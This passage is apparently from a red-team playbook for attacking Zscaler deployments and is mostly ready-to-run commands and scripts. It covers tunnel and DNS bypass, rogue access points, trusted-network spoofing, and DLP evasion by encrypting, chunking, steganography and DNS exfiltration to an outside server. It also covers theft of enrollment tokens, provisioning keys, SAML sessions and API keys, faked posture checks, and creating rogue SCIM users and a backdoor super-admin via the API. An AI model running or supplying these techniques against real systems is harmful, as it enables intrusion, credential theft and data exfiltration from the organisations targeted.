# This makes Zscaler tunnel fail — Client Connector may fall back to "fail open"
# or "fail closed" depending on configuration

# 7. Method: Trusted network detection abuse (see 3e.8)
```

#### 3e.3 Network-Level Bypass

**Description:** Even with Client Connector running, you can bypass Zscaler by manipulating network configuration.

**Steps:**
```bash
# 1. Change DNS servers to prevent Zscaler DNS interception
# Windows:
netsh interface ipv4 set dns name="Wi-Fi" static 8.8.8.8 primary
netsh interface ipv4 add dns name="Wi-Fi" 1.1.1.1 index=2

# macOS:
networksetup -setdnsservers "Wi-Fi" 8.8.8.8 1.1.1.1

# Linux:
echo "nameserver 8.8.8.8" | sudo tee /etc/resolv.conf

# 2. Add static routes that bypass the Zscaler tunnel
# Route specific traffic outside the tunnel
# Windows:
route add <your-c2-ip>/32 <default-gateway> metric 1
# macOS/Linux:
sudo ip route add <your-c2-ip>/32 via <default-gateway> dev eth0

# 3. Use a different network interface
# If the machine has multiple NICs (Wi-Fi + Ethernet + cellular)
# Zscaler may only enforce on one interface
# Windows: Check binding order in network settings
# Bring up an alternative interface and route traffic through it

# 4. USB tethering to a phone
# Creates a new network interface that may not be covered by Zscaler
# Especially if Client Connector is configured for specific interfaces

# 5. Hotspot bypass
# Connect to a mobile hotspot — the new network may trigger
# "trusted network" detection differently

# 6. VPN that conflicts with Zscaler tunnel
# Some VPNs take over routing and break Zscaler's tunnel
# WireGuard, OpenVPN, or commercial VPNs may override Zscaler's routes
wg-quick up wg0  # WireGuard
openvpn --config bypass.ovpn  # OpenVPN
```

#### 3e.4 Captive Portal Detection Abuse

**Description:** Client Connector detects captive portals (hotel Wi-Fi, airport) and temporarily disables enforcement to allow authentication. This can be abused.

**Steps:**
```bash
# 1. Zscaler detects captive portals by checking specific URLs
# Common detection URLs:
# http://gateway.zscaler.net/generate_204
# http://connectivitycheck.gstatic.com/generate_204
# http://captive.apple.com
# http://www.msftconnecttest.com/connecttest.txt

# 2. Set up a rogue AP or DNS that mimics captive portal responses
# Configure DNS to redirect Zscaler's captive portal check URLs
# to a page that triggers the captive portal detection

# 3. Using hostapd for rogue AP:
cat > /tmp/hostapd.conf << 'EOF'
interface=wlan0
driver=nl80211
ssid=FreeWiFi
hw_mode=g
channel=6
wmm_enabled=0
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=0
EOF
hostapd /tmp/hostapd.conf

# 4. Set up DHCP and DNS that mimics captive portal
# dnsmasq config that returns the captive portal page:
dnsmasq --dhcp-range=192.168.1.2,192.168.1.254,12h \
  --address=/#/192.168.1.1 \
  --interface=wlan0

# 5. Serve a captive portal page that Zscaler will detect
# This should cause Client Connector to temporarily suspend enforcement
# allowing the user to "authenticate" — during which time traffic is direct

# 6. Alternative: Modify the host's captive portal detection
# Windows registry:
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\NetworkConnectivityStatusIndicator" \
  /v NoActiveProbe /t REG_DWORD /d 1 /f
```

**Detection Risk:** MEDIUM — Captive portal events are logged. Repeated captive portal detections from an internal network will be suspicious.

#### 3e.5 Trusted Network Detection Manipulation

**Description:** Client Connector can be configured to disable ZIA when on a "trusted network" (e.g., corporate office). Spoofing the trusted network indicators disables enforcement.

**Prerequisites:** Knowledge of what constitutes a "trusted network" in the deployment.

**Steps:**
```bash
# Trusted network detection methods used by Zscaler:
# 1. DNS suffix match (e.g., if DNS suffix is "corp.targetcorp.com" → trusted)
# 2. DNS server IP match (e.g., if DNS is 10.1.1.1 → trusted)
# 3. Trusted DNS resolution (specific hostname resolves to specific IP)
# 4. Network range (source IP is in corporate range)

# Method 1: Spoof DNS suffix
# Windows:
netsh interface ipv4 set dns name="Wi-Fi" static 10.1.1.1  # Corporate DNS IP
# Or set connection-specific DNS suffix:
# Network adapter → Properties → IPv4 → Advanced → DNS → DNS suffix

# Method 2: Set up a DNS server that mimics corporate DNS
# If trusted network checks for: resolve "trusted.corp.com" → 10.0.0.1
# Set up your DNS to respond correctly:
# dnsmasq --address=/trusted.corp.com/10.0.0.1

# Method 3: DHCP server that provides corporate-looking settings
# Set up a DHCP server with:
# - DNS suffix: corp.targetcorp.com  
# - DNS server: 10.1.1.1 (your server that mimics corporate DNS)
# - Domain: targetcorp.com

# Method 4: If trusted network is based on SSID
# Create a Wi-Fi network with the same SSID as the corporate network

# Steps to identify trusted network conditions:
# 1. Check Client Connector config
type "C:\ProgramData\Zscaler\ZSATunnel\config.json" 2>nul | findstr -i "trusted"

# 2. Check registry
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /s | findstr -i "trusted"

# 3. Watch Client Connector behavior when connecting to corporate network
# Note what triggers "Trusted Network" status
```

**Detection Risk:** MEDIUM — If you successfully spoof the trusted network, Client Connector reports the user as "on trusted network" which is a normal state. However, if the user is known to be remote, this may be suspicious.

#### 3e.6 Split Tunnel Abuse

**Description:** In Z-Tunnel 1.0 or split tunnel configurations, not all traffic goes through Zscaler. Identifying and exploiting the split is key.

**Steps:**
```bash
# 1. Identify what's tunneled vs. direct
# In Z-Tunnel 1.0: only HTTP/HTTPS (ports 80, 443) is tunneled
# Everything else (SSH, RDP, custom ports) goes direct

# 2. Test non-HTTP ports
for port in 22 53 8080 8443 3389 5900 993 995; do
  nc -z -w3 your-server.com $port 2>/dev/null && \
    echo "Port $port: direct (bypasses Zscaler)" || \
    echo "Port $port: blocked or tunneled"
done

# 3. If Z-Tunnel 1.0 is in use:
# Use ANY non-HTTP protocol for C2
# SSH on port 22:
ssh -D 1080 -N user@your-server.com
# Raw TCP on port 8443:
# Use your C2 framework on a non-standard port

# 4. Even in Z-Tunnel 2.0, check for split tunnel exclusions
# Some IPs/apps may be excluded from the tunnel
# Check Client Connector config for exclude lists:
findstr /i "exclude\|bypass\|split" "C:\ProgramData\Zscaler\ZSATunnel\config.json"

# 5. VPN applications often create split tunnel conflicts
# If a VPN is installed alongside Zscaler, the VPN may create routes
# that bypass the Zscaler tunnel for certain traffic
```

#### 3e.7 Enrollment Token Theft

**Description:** Client Connector uses enrollment tokens for initial setup. Stealing these tokens allows enrolling rogue devices into the Zscaler deployment.

**Steps:**
```bash
# 1. Find enrollment tokens on existing endpoints
# Windows:
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v cloudToken 2>nul
type "C:\ProgramData\Zscaler\ZSATunnel\config.json" | findstr -i "token\|cloud"

# macOS:
defaults read /Library/Application\ Support/Zscaler/ZscalerApp com.zscaler.cloudToken 2>/dev/null
cat /Library/Application\ Support/Zscaler/config.json | grep -i token

# 2. Check deployment scripts/GPOs for tokens
# MDM profiles, SCCM packages, Intune configurations
# These often contain cloud name and enrollment token in plaintext

# 3. Search file shares for deployment documentation
find /mnt/shares -name "*.ps1" -o -name "*.bat" | \
  xargs grep -l "zscaler\|cloudtoken\|enrollment" 2>/dev/null

# 4. Search Active Directory for Zscaler deployment GPOs
# PowerShell:
# Get-GPO -All | Where-Object { $_.DisplayName -match "Zscaler" }
# Get-GPOReport -All -ReportType XML | Select-String "Zscaler|cloudToken"

# 5. With the enrollment token, install Client Connector on your attack machine
# This gives you legitimate tunnel access through the target's Zscaler tenant
# And potentially access to ZPA applications
```

**Detection Risk:** MEDIUM — Enrolling a new device creates a log entry. But if the token is valid, it's a legitimate enrollment. Anomaly detection may flag enrollment from an unusual location.

### 3f. URL/Category Bypass

#### 3f.1 URL Categorization Evasion

**Description:** Zscaler blocks URLs based on categories. Uncategorized or miscategorized domains bypass URL filtering policies.

**Steps:**
```bash
# 1. Check if your domain/IP is categorized
# Zscaler URL lookup:
# https://sitereview.zscaler.com/
# Submit your domain and check the category

# 2. Use uncategorized domains
# Freshly registered domains may not be categorized yet
# Zscaler has a "Newly Registered Domains" category — but there's a delay
# The window between registration and categorization is your opportunity

# 3. Time windows for newly registered domains:
# - Zscaler typically categorizes within 24-72 hours
# - Some domains take longer (especially if low traffic)
# - Use domains registered >7 days ago but <30 days for best balance

# 4. IP-based access (no domain = no category)
curl -k "https://<your-server-ip>/c2" -H "Host: legitimate-site.com"

# 5. URL shortener abuse
# Some URL shorteners may be in allowed categories
# bit.ly, tinyurl.com, t.co → often categorized as "URL Shortener"
# Some orgs allow this category
# Create shortened URL to your C2:
curl -s "http://tinyurl.com/api-create.php?url=https://your-c2-server.com/payload"

# 6. Abuse cloud service URLs
# *.github.io → "Technology" or "Business"
# *.herokuapp.com → "Cloud Services"
# *.workers.dev → "Technology"  
# *.pages.dev → "Technology"
# *.netlify.app → "Technology"
# *.vercel.app → "Technology"
# Host your C2 callbacks on these platforms

# 7. Punycode/IDN domain abuse
# Register an internationalized domain that looks like a legitimate domain
# xn--80ak6aa92e.com might render as something that looks legitimate
# Some URL filters don't properly handle punycode
```

#### 3f.2 Newly Registered Domain Timing

```bash
# Zscaler's "Newly Registered Domains" (NRD) detection:
# - Domains registered within the last 30 days are flagged
# - But the feed has update intervals (not real-time)
# - Some orgs block NRDs, others only log

# Strategy:
# 1. Register domains well in advance (>30 days before engagement)
# 2. Age them with legitimate content and SSL certs
# 3. Submit for categorization as "Business" or "Information Technology"
# 4. Use them during the engagement

# Check NRD status:
whois your-domain.com | grep "Creation Date"
# Calculate days since registration
CREATED=$(whois your-domain.com | grep "Creation Date" | head -1 | awk '{print $NF}')
echo "Domain age: $(( ($(date +%s) - $(date -d "$CREATED" +%s)) / 86400 )) days"
```

### 3g. DLP Bypass

#### 3g.1 Encoding/Encryption to Evade DLP

**Description:** Zscaler's DLP engine inspects content for sensitive patterns (SSN, credit cards, PII). Encoding or encrypting data before exfiltration evades pattern matching.

**Steps:**
```bash
# 1. Base64 encoding (basic, may be detected by advanced DLP)
cat sensitive_data.txt | base64 | curl -X POST https://your-server.com/upload \
  -H "Content-Type: text/plain" --data-binary @-

# 2. Multiple encoding layers
cat sensitive_data.txt | base64 | xxd -p | curl -X POST https://your-server.com/upload \
  -H "Content-Type: text/plain" --data-binary @-

# 3. AES encryption (undetectable by DLP)
openssl enc -aes-256-cbc -salt -pbkdf2 -in sensitive_data.txt -out encrypted.bin \
  -pass pass:YourSecretKey
curl -X POST https://your-server.com/upload \
  -H "Content-Type: application/octet-stream" --data-binary @encrypted.bin

# 4. XOR with a key (lightweight, fast)
python3 -c "
import sys
key = b'secretkey'
data = open('sensitive_data.txt','rb').read()
xored = bytes([b ^ key[i%len(key)] for i,b in enumerate(data)])
sys.stdout.buffer.write(xored)
" | curl -X POST https://your-server.com/upload \
  -H "Content-Type: application/octet-stream" --data-binary @-

# 5. Compress then encrypt
tar czf - sensitive_data/ | \
  openssl enc -aes-256-cbc -salt -pbkdf2 -pass pass:YourKey | \
  curl -X POST https://your-server.com/upload \
  -H "Content-Type: application/octet-stream" --data-binary @-
```

#### 3g.2 Steganography

```bash
# Hide data in images that pass through as normal traffic

# Using steghide:
steghide embed -cf innocent_photo.jpg -ef sensitive_data.txt -p password
# Upload the image to any image-sharing service or your server
curl -X POST https://your-server.com/upload \
  -F "file=@innocent_photo.jpg"

# Extract on the other end:
steghide extract -sf innocent_photo.jpg -p password

# Using Python + PIL for PNG steganography:
python3 << 'PYEOF'
from PIL import Image
import sys

def encode(image_path, data, output_path):
    img = Image.open(image_path)
    binary = ''.join(format(b, '08b') for b in data.encode())
    pixels = list(img.getdata())
    new_pixels = []
    idx = 0
    for pixel in pixels:
        new_pixel = list(pixel)
        for i in range(3):  # RGB channels
            if idx < len(binary):
                new_pixel[i] = (new_pixel[i] & 0xFE) | int(binary[idx])
                idx += 1
        new_pixels.append(tuple(new_pixel))
    img.putdata(new_pixels)
    img.save(output_path)

encode('input.png', open('sensitive_data.txt').read(), 'output.png')
PYEOF

# Using LSB steganography in audio files:
# pip install stegolsb
stegolsb wavsteg -h -i audio.wav -s sensitive_data.txt -o steg_audio.wav
```

#### 3g.3 Chunked Transfer and Metadata Exfiltration

```bash
# 1. Chunked transfer encoding — break data across multiple requests
# DLP may not reassemble and analyze chunked data

# Split file into small chunks
split -b 1024 sensitive_data.txt chunk_
for chunk in chunk_*; do
  curl -s -X POST "https://your-server.com/upload/$chunk" \
    --data-binary @$chunk \
    -H "Content-Type: application/octet-stream"
  sleep $((RANDOM % 30 + 10))  # Random delay between chunks
done

# 2. Metadata exfiltration — hide data in HTTP headers, DNS queries, etc.
# In HTTP headers:
curl -X GET "https://legitimate-site.com/" \
  -H "X-Request-ID: $(echo 'sensitive data chunk 1' | base64)" \
  -H "X-Correlation-ID: $(echo 'sensitive data chunk 2' | base64)"

# In DNS queries (data in subdomain labels):
# Each label max 63 chars, total query max 253 chars
DATA=$(echo "sensitive data" | base64 | tr '+/' '-_' | tr -d '=')
nslookup $DATA.exfil.your-domain.com

# 3. Using allowed file-sharing services
# Upload to OneDrive/SharePoint/Google Drive that's whitelisted
# Zscaler DLP may not apply to whitelisted cloud apps (depends on config)
```

---

## 4. ZPA (Private Access) Attacks

### 4a. App Connector Attacks

#### 4a.1 App Connector Enumeration

**Description:** Identifying App Connectors and understanding their network position reveals lateral movement opportunities.

**Steps:**
```bash
# 1. If you're inside the network, find App Connectors
# App Connectors make outbound connections to Zscaler broker
# They typically connect to *.prod.zpath.net or connector.<cloud>.net

# Monitor DNS for ZPA-related queries:
tcpdump -i any port 53 -n 2>/dev/null | grep -i "zpath\|broker\|connector\|zscaler"

# 2. Network scan for App Connector VMs
# App Connectors are typically CentOS/Ubuntu VMs or Docker containers
# They have specific open ports for management
nmap -sV -p 22,443,8443 10.0.0.0/24

# 3. Check for App Connector processes
# If you have access to a suspected App Connector:
ps aux | grep -i "zpa\|connector\|zscaler"
systemctl list-units | grep -i "zscaler\|zpa"
ls /opt/zscaler/

# 4. App Connector configuration files
cat /opt/zscaler/var/provision_key 2>/dev/null
cat /opt/zscaler/etc/*.conf 2>/dev/null
ls -la /opt/zscaler/var/certs/

# 5. App Connector provisioning keys
# These keys are used during initial setup and may be reusable
find / -name "provision_key" -o -name "provisioning*" 2>/dev/null
grep -r "provisioning\|provision_key" /opt/zscaler/ 2>/dev/null
```

#### 4a.2 App Connector Compromise

**Description:** Compromising an App Connector gives you the network position of a trusted internal system — all ZPA traffic routes through it.

**Steps:**
```bash
# 1. App Connectors are typically minimal Linux VMs
# Attack vectors:
# - SSH brute force (if SSH is exposed)
# - Default credentials (check for unchanged defaults)
# - Linux kernel exploits (if not patched)
# - Supply chain (compromise the VM template)

# 2. If you compromise the App Connector:
# a) You're now on the internal network with the connector's access
# b) The connector can reach the application segments it serves
# c) You can sniff traffic that flows through the connector

# List network interfaces and routes
ip addr show
ip route show
iptables -L -n

# Check what the connector can reach
# Application segments define what IPs/ports the connector serves
cat /opt/zscaler/etc/zpa_connector.conf 2>/dev/null

# 3. Lateral movement from App Connector
# The connector typically has broad network access to reach application segments
# Scan from the connector:
nmap -sn 10.0.0.0/24
nmap -sV -p 22,80,443,445,3389 10.0.0.0/24

# 4. Intercept ZPA traffic through the connector
# Traffic flows: User → Zscaler Broker → App Connector → Application
# On the connector, you can:
tcpdump -i any -w zpa_traffic.pcap
# This captures all traffic flowing through the connector to internal apps

# 5. Use the connector's trusted network position
# The connector is trusted by internal applications
# Impersonate the connector's IP for internal access
```

#### 4a.3 Provisioning Key Theft

**Description:** App Connector provisioning keys allow registering new connectors with the Zscaler tenant. A stolen key lets you deploy a rogue connector.

**Steps:**
```bash
# 1. Find provisioning keys
# On existing connectors:
cat /opt/zscaler/var/provision_key 2>/dev/null
strings /opt/zscaler/bin/* | grep -i "provision\|token" 2>/dev/null

# In deployment automation:
find / -path "*/terraform/*" -name "*.tf" | xargs grep -l "zpa_provisioning_key" 2>/dev/null
find / -path "*/ansible/*" -name "*.yml" | xargs grep -l "provisioning_key" 2>/dev/null

# In IT documentation:
find /mnt/shares -name "*.docx" -o -name "*.pdf" -o -name "*.txt" | \
  xargs grep -l "provisioning" 2>/dev/null

# In config management (Chef, Puppet, Salt):
find / -name "*.rb" -o -name "*.pp" -o -name "*.sls" | \
  xargs grep -l "zscaler.*provision" 2>/dev/null

# 2. Deploy a rogue App Connector with the stolen key
# Download the App Connector package from Zscaler
# Use the stolen provisioning key during setup
# Your rogue connector joins the target's ZPA deployment
# You now have inside-out access to the private network segments

# 3. Note: Provisioning keys may have usage limits or expiration
# Check if the key is single-use or multi-use
# Some keys are limited to specific connector groups
```

### 4b. ZPA Policy Bypass

#### 4b.1 Application Segment Enumeration

**Description:** Understanding which applications are defined and how broadly they're configured reveals access opportunities.

**Steps:**
```bash
# 1. From a compromised endpoint with Client Connector:
# ZPA apps resolve to synthetic IPs (100.64.0.0/10)
# Enumerate by DNS brute forcing internal hostnames

# Wordlist of common internal hostnames
cat > internal_hosts.txt << 'EOF'
intranet
portal
wiki
jira
confluence
gitlab
jenkins
artifactory
nexus
sonarqube
grafana
kibana
splunk
elastic
vault
consul
k8s
kubernetes
rancher
openshift
mail
exchange
owa
vpn
citrix
rdp
rdweb
adfs
sso
idp
hr
erp
sap
oracle
sql
db
admin
mgmt
monitor
nagios
zabbix
prtg
ansible
puppet
chef
EOF

for host in $(cat internal_hosts.txt); do
  for domain in targetcorp.com corp.targetcorp.com internal.targetcorp.com; do
    ip=$(dig +short $host.$domain 2>/dev/null | head -1)
    if [ -n "$ip" ]; then
      if echo "$ip" | grep -q "100.64"; then
        echo "[ZPA APP] $host.$domain → $ip"
      else
        echo "[DIRECT] $host.$domain → $ip"
      fi
    fi
  done
done

# 2. Check Client Connector logs for accessed ZPA applications
grep -ri "application\|app_segment\|server_group" \
  "C:\ProgramData\Zscaler\logs\" 2>/dev/null

# 3. If you have admin portal access:
# ZPA Admin → Application Segments → shows all defined apps
# Look for overly broad definitions:
# - Wildcards: *.targetcorp.com
# - Wide IP ranges: 10.0.0.0/8
# - All ports: *
```

#### 4b.2 Posture Check Bypass/Spoofing

**Description:** ZPA access policies may require device posture compliance (OS version, disk encryption, AV, domain-joined). Spoofing these checks can grant access.

**Steps:**
```bash
# 1. Understand what posture checks are enforced
# Client Connector collects and reports:
# - OS version
# - Disk encryption status
# - Antivirus status
# - Domain join status
# - Firewall status
# - Client certificate presence
# - Specific process running
# - Registry key values (Windows)
# - File existence

# 2. Posture data is collected by Client Connector and sent to Zscaler
# If you can modify what Client Connector reports...

# Method 1: Modify the posture check data in transit
# Client Connector sends posture data to Zscaler via the tunnel
# Intercept and modify if possible (difficult with TLS)

# Method 2: Satisfy the posture checks legitimately
# - Enable BitLocker/FileVault for disk encryption check
# - Install any AV for antivirus check
# - Join a domain (if you control one) for domain join check

# Method 3: Mock the posture check signals
# Windows — Fake disk encryption status:
# Some checks query WMI: Win32_EncryptableVolume
# Or registry: HKLM\SOFTWARE\Microsoft\BitLocker

# Windows — Fake domain join:
# Posture may check: (Get-WmiObject Win32_ComputerSystem).PartOfDomain
# or registry: HKLM\SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Domain

# Windows — Fake running process:
# If posture checks for a specific process (e.g., CrowdStrike):
# Create a dummy process with that name:
copy nul "C:\temp\CSFalconService.exe"
start "" "C:\temp\CSFalconService.exe"  # Won't run but process may show

# Better: Create a legitimate-looking process
# Write a small exe that just sleeps:
# gcc -o CSFalconService.exe -x c - <<< "int main(){while(1) sleep(86400);}"

# Method 4: Use a compliant device
# If you have access to a compliant corporate device
# Extract the device certificate and use it on your attack machine
# See Section 8 for certificate extraction

# 3. If the posture check requires a specific Client Connector version:
# Install that version on your machine
# Use the stolen enrollment token to enroll
```

#### 4b.3 Session Token Theft and Replay

```bash
# 1. ZPA uses SAML for authentication
# Steal the SAML assertion or session cookie

# Method 1: Extract from browser
# Chrome: Developer Tools → Application → Cookies
# Look for cookies from *.zscaler.net, *.zscloud.net, *.private.zscaler.com

# Method 2: From Client Connector
# Session tokens are stored in memory or files
# Windows:
findstr /s /i "token\|session\|cookie\|saml" "C:\ProgramData\Zscaler\*"

# Method 3: MITM the SAML flow (if SSL inspection bypass exists)
# The SAML assertion goes through the IdP → Zscaler
# If you can intercept this flow, you can capture the assertion

# 2. Replay the token
# Use the captured session token in a different Client Connector instance
# Or use it to directly access the ZPA API

# 3. Check token lifetime and refresh behavior
# ZPA sessions typically have a timeout (configurable, default 24h)
# If the token doesn't expire, it's valid until the session is terminated
```

#### 4b.4 SAML Assertion Manipulation

```bash
# If you can intercept SAML assertions (IdP compromise, MITM):

# 1. Capture the SAML response
# Intercept with Burp Suite during ZPA authentication

# 2. Decode the SAML assertion
echo "<base64_saml_response>" | base64 -d | xmllint --format -

# 3. Modify attributes for privilege escalation
# Change group membership:
# <Attribute Name="memberOf">
#   <AttributeValue>ZPA-Admin-Access</AttributeValue>
# </Attribute>

# Change user identity:
# <NameID>admin@targetcorp.com</NameID>

# 4. Re-encode and submit
# Only works if SAML response is not properly signed
# Or if you have the IdP's signing key (from IdP compromise)

# 5. Golden SAML attack (if you have the IdP signing certificate):
# Use tools like ADFSDump + shimit:
# python shimit.py -idp https://adfs.targetcorp.com \
#   -pk adfs_signing_key.pem \
#   -c adfs_signing_cert.pem \
#   -u admin@targetcorp.com \
#   -n admin \
#   -r https://admin.zscaler.net
```

### 4c. ZTNA Bypass Patterns

#### 4c.1 Device Trust Bypass

```bash
# ZPA can require device trust (managed device, MDM enrolled, etc.)

# 1. Check what device trust mechanism is used
# - Certificate-based (device certificate from MDM)
# - Domain join verification
# - Intune/Jamf compliance
# - Client certificate in TPM

# 2. Extract device certificates
# Windows — from local machine store:
# PowerShell:
# $cert = Get-ChildItem Cert:\LocalMachine\My | Where-Object {$_.Subject -match "Zscaler"}
# Export-Certificate -Cert $cert -FilePath zscaler_device_cert.cer
# For private key (if exportable):
# $cert.PrivateKey | Export-Clixml private_key.xml

# 3. If cert is in TPM (non-exportable):
# Mimikatz: crypto::certificates /export
# Or use TPM key wrapping attacks

# 4. Use the extracted cert on your attack machine
# Import into your machine's certificate store
# Configure Client Connector to use it

# 5. Alternatively, enroll your device in the target's MDM
# If you have credentials, enroll via:
# Intune: Settings → Access work or school → Connect
# Using the user's credentials
```

---

## 5. Authentication & Admin Portal Attacks

### 5.1 Admin Portal Attack Surface

```bash
# Zscaler admin portal URLs by cloud:
PORTALS="
admin.zscaler.net
admin.zscloud.net  
admin.zscalerone.net
admin.zscalertwo.net
admin.zscalerthree.net
"

# 1. Identify the target's admin portal
for portal in $PORTALS; do
  echo "=== $portal ==="
  curl -sI "https://$portal" -o /dev/null -w "HTTP %{http_code}\n"
done

# 2. Login page analysis
curl -sL "https://admin.zscaler.net" | grep -i "form\|input\|saml\|sso\|login"

# 3. Check for direct login vs. SAML redirect
# If SAML: authentication goes through the org's IdP first
# If direct: username/password to Zscaler directly (less common)

# 4. API endpoints (Zscaler ZIA API v1):
# https://zsapi.zscaler.net/api/v1/
# Endpoints:
# POST /authenticatedSession   — Login
# GET  /webApplicationRules    — URL filtering rules
# GET  /urlCategories          — URL categories
# GET  /urlFilteringRules      — URL filtering policies
# GET  /firewallRules          — Firewall rules
# GET  /dlpDictionaries        — DLP dictionaries
# GET  /sslInspectionRules     — SSL inspection rules
# GET  /adminUsers             — Admin user list

# 5. ZPA API endpoints:
# https://config.private.zscaler.com/mgmtconfig/v1/admin/
# https://config.private.zscaler.com/userconfig/v1/admin/
```

### 5.2 SAML/SSO Integration Attacks

```bash
# 1. Identify the IdP used for Zscaler SSO
# Observe the redirect during login
curl -sL "https://admin.zscaler.net/signin" -D - 2>/dev/null | grep -i "location\|saml\|redirect"

# 2. If using Azure AD:
# Check for Azure AD misconfigurations
# Enumerate the app registration for Zscaler
# https://login.microsoftonline.com/<tenant>/.well-known/openid-configuration

# 3. If using Okta:
# Check for API access
curl -s "https://targetcorp.okta.com/api/v1/apps" \
  -H "Authorization: SSWS <stolen_api_key>" 2>/dev/null | jq '.[].label'
# Find the Zscaler app

# 4. SAML response manipulation
# If you intercept the SAML flow:
# - Modify group claims to add admin groups
# - Change email/UPN to impersonate admins
# - Modify attribute values for role escalation

# 5. IdP-initiated login abuse
# If IdP-initiated login is enabled, you can craft SAML requests
# without going through Zscaler first

# 6. Check for SAML vulnerabilities:
# - Signature wrapping (XSW) attacks
# - Missing signature validation
# - Comment injection in NameID
# - SAML token replay
# Use Burp Suite extensions: SAML Raider, SAMLExtractor

# 7. OAuth/OIDC attacks (if OIDC is used):
# - Token theft from browser storage
# - Authorization code interception
# - Client secret exposure
```

### 5.3 API Key Exposure and Abuse

```bash
# 1. Search for Zscaler API keys in common locations
# Source code repositories:
grep -rn "zscaler\|zsapi\|zs_api_key\|ZIA_API" /path/to/repos/ 2>/dev/null

# GitHub dorking:
# "zsapi" "apiKey" org:targetcorp
# "zscaler" "client_secret" org:targetcorp
# "ZSCALER_API_KEY" filename:.env
# "zscaler" "api_key" filename:terraform.tfvars
# "zscaler" "password" filename:config

# 2. Check Terraform state and vars
find / -name "terraform.tfstate" -exec grep -l "zscaler" {} \; 2>/dev/null
find / -name "*.tfvars" -exec grep -l "zscaler" {} \; 2>/dev/null

# Example Terraform provider config (what to look for):
# provider "zscaler" {
#   api_key    = "EXPOSED_API_KEY"
#   username   = "admin@targetcorp.com"
#   password   = "EXPOSED_PASSWORD"
#   cloud      = "zscaler.net"
# }

# 3. Check environment variables on CI/CD systems
# Jenkins, GitLab CI, GitHub Actions, Azure DevOps
# Look for: ZSCALER_API_KEY, ZSCALER_USERNAME, ZSCALER_PASSWORD
# ZPA: ZPA_CLIENT_ID, ZPA_CLIENT_SECRET, ZPA_CUSTOMER_ID

# 4. Check password managers and keyvaults
# Azure Key Vault, AWS Secrets Manager, HashiCorp Vault
# Look for secrets named *zscaler*

# 5. Use found API credentials
# ZIA API authentication:
# The API key requires timestamp-based obfuscation
python3 << 'PYEOF'
import time, requests

api_key = "FOUND_API_KEY"
username = "admin@targetcorp.com"
password = "FOUND_PASSWORD"
base_url = "https://zsapi.zscaler.net"

# Obfuscate API key with timestamp
now = str(int(time.time() * 1000))
n = now[-6:]
r = str(int(n) >> 1).zfill(6)
key = ""
for i in range(len(n)):
    key += api_key[int(n[i])]
for i in range(len(r)):
    key += api_key[int(r[i]) + 2]

# Authenticate
session = requests.Session()
resp = session.post(f"{base_url}/api/v1/authenticatedSession", json={
    "apiKey": key,
    "username": username,
    "password": password,
    "timestamp": now
})
print(f"Auth: {resp.status_code}")

if resp.status_code == 200:
    # Enumerate configuration
    print("\n=== Admin Users ===")
    print(session.get(f"{base_url}/api/v1/adminUsers").json())
    
    print("\n=== URL Filtering Rules ===")
    print(session.get(f"{base_url}/api/v1/urlFilteringRules").json())
    
    print("\n=== Firewall Rules ===")
    print(session.get(f"{base_url}/api/v1/firewallRules").json())
    
    print("\n=== SSL Inspection Rules ===")
    rules = session.get(f"{base_url}/api/v1/sslInspectionRules").json()
    print(rules)
    # Look for "Do Not Inspect" rules — these reveal bypass categories
PYEOF
```

### 5.4 SCIM Provisioning Attacks

```bash
# SCIM (System for Cross-domain Identity Management) syncs users from IdP to Zscaler
# If you can access the SCIM endpoint, you can manipulate user/group membership

# 1. Find SCIM configuration
# SCIM endpoints are typically in the IdP configuration for the Zscaler app
# Okta: Applications → Zscaler → Provisioning → SCIM Connection
# Azure AD: Enterprise Apps → Zscaler → Provisioning

# 2. SCIM token theft
# The SCIM bearer token is stored in the IdP configuration
# If you compromise the IdP admin, you can extract it

# 3. Direct SCIM API abuse
# With the SCIM token, you can:
# - Create new users in Zscaler
# - Add users to admin groups
# - Modify user attributes

# Create a user via SCIM:
curl -X POST "https://scim.zscaler.net/scim/v2/Users" \
  -H "Authorization: Bearer $SCIM_TOKEN" \
  -H "Content-Type: application/scim+json" \
  -d '{
    "schemas": ["urn:ietf:params:scim:schemas:core:2.0:User"],
    "userName": "attacker@targetcorp.com",
    "name": {"givenName": "Pentest", "familyName": "User"},
    "emails": [{"value": "attacker@targetcorp.com", "primary": true}],
    "active": true,
    "groups": [{"value": "admin-group-id", "display": "ZscalerAdmins"}]
  }'

# 4. Enumerate existing users via SCIM
curl -s "https://scim.zscaler.net/scim/v2/Users?count=100" \
  -H "Authorization: Bearer $SCIM_TOKEN" | jq '.Resources[].userName'
```

### 5.5 Admin Role Escalation

```bash
# Within the Zscaler admin console, there are different admin roles:
# - Super Admin (full access)
# - Admin (most access)  
# - Read-Only Admin
# - Functional Admin (specific modules only)
# - Auditor (read-only with audit access)

# 1. If you have any admin access, check your role
# Via API:
curl -s "$ZIA_API/api/v1/adminUsers" | jq '.[] | {login, role}'

# 2. Check for role misconfiguration
# Some deployments grant overly broad roles
# A "URL Filtering Admin" may also have access to create firewall rules

# 3. Privilege escalation via API
# If your role allows API access, you may be able to:
# - Modify your own role (if role management is accessible)
# - Create new admin accounts with higher privileges
# - Modify policies that your UI role doesn't show

# Create a new super admin:
curl -X POST "$ZIA_API/api/v1/adminUsers" \
  -H "Content-Type: application/json" \
  -d '{
    "loginName": "backdoor-admin@targetcorp.com",
    "userName": "Backup Admin",
    "password": "ComplexP@ss123!",
    "role": {"id": 1},
    "adminScopeScopeEntities": [],
    "isEnabled": true
  }'

# 4. Session hijacking
# If you can capture an admin's session cookie (JSESSIONID)
# Replay the cookie in your browser to hijack the session

# 5. Check for API keys with broader access than the admin's UI role
# API keys may not be scoped to the same role as the UI login
```

### 5.6 Zscaler Terraform Provider Credential Exposure

```bash
# The Zscaler Terraform provider stores credentials in multiple locations

# 1. Search for Terraform configurations
find / -name "*.tf" -exec grep -l "zscaler" {} \; 2>/dev/null
find / -name "terraform.tfstate" 2>/dev/null
find / -name "*.tfvars" 2>/dev/null

# 2. Extract credentials from .tfvars files
grep -rn "api_key\|password\|client_secret\|api_token" /path/to/*.tfvars

# 3. Extract from tfstate (contains all resource attributes in plaintext)
cat terraform.tfstate | jq '.resources[] | select(.type | startswith("zscaler"))'

# 4. Check CI/CD pipeline environment variables
# GitHub Actions: .github/workflows/*.yml
